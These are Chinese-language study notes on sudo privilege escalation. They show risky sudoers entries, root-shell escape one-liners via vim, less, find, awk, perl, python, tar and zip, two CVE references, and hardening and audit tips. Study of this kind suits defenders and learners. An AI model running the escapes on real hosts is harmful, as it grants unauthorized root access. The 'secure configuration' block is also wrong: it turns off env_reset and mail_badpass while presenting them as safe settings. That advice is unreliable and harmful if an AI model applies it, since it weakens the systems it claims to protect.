# **· Sudo 基础概念**

##  什么是 Sudo

> Sudo（Superuser DO）允许授权用户以 root 或其他用户的身份执行命令，无需知道 root 密码。

## Sudo 安全模型

基于 `/etc/sudoers` 配置文件

![1769085753130](images/1769085753130.png)

提供精细的权限控制

记录所有 sudo 操作到日志

## Sudoers 文件配置分析

```bash
# 查看当前用户的sudo权限
sudo -l

root@jarway-virtual-machine:~# sudo -l
匹配 %2$s 上 %1$s 的默认条目：
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

用户 root 可以在 jarway-virtual-machine 上运行以下命令：
    (ALL : ALL) ALL

```

![1769087203729](images/1769087203729.png)

## 常见危险配置

```bash
# 危险配置示例：
# 1. ALL权限
user ALL=(ALL) ALL

# 2. 无密码sudo
user ALL=(ALL) NOPASSWD: ALL

# 3. 通配符滥用
user ALL=(ALL) /usr/bin/chmod *

# 4. 环境变量保持
user ALL=(ALL) SETENV: /usr/bin/python
```

---

# **· Sudo 提权技术分类**

## (1) 直接获取Shell

```bash
# 如果有任意命令的sudo权限
sudo /bin/bash
sudo su -
sudo -i

# 如果有特定编辑器的sudo权限
sudo vim
# 在vim中：:!/bin/bash

sudo less /etc/passwd
# 在less中：!/bin/bash

sudo more /etc/passwd
# 在more中：!/bin/bash
```

## (2)通过特定程序提权

```bash
# 如果有find的sudo权限
sudo find / -exec /bin/bash \;

# 如果有awk的sudo权限
sudo awk 'BEGIN {system("/bin/bash")}'

# 如果有perl的sudo权限
sudo perl -e 'exec "/bin/bash"'

# 如果有python的sudo权限
sudo python -c 'import os; os.system("/bin/bash")'

# 如果有tar的sudo权限
sudo tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/bash

# 如果有zip的sudo权限
TF=$(mktemp -u)
sudo zip $TF /etc/hosts -T -TT 'sh #'
```

---

# **· 相关CVE**

CVE-2021-3156

CVE-2019-14287

---

# **· Sudoers 配置最佳实践**

```bash
# 最小权限原则
# 1. 避免ALL权限
# 2. 避免NOPASSWD
# 3. 避免通配符
# 4. 指定完整命令路径

# 良好示例：
user ALL=(root) /usr/bin/apt update, /usr/bin/apt upgrade
user ALL=(www-data) /usr/bin/systemctl restart apache2
```

> 安全配置示例

```bash
# /etc/sudoers 安全配置
Defaults !env_reset
Defaults !mail_badpass
Defaults secure_path="/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"
Defaults logfile="/var/log/sudo.log"
Defaults log_input, log_output
Defaults iolog_dir="/var/log/sudo-io/%{user}"
Defaults requiretty
Defaults use_pty
```

```bash
# 审计sudo使用
grep sudo /var/log/auth.log
ausearch -m SUDO -i

# 检查sudoers文件权限
ls -l /etc/sudoers /etc/sudoers.d/

# 验证配置语法
visudo -c
```

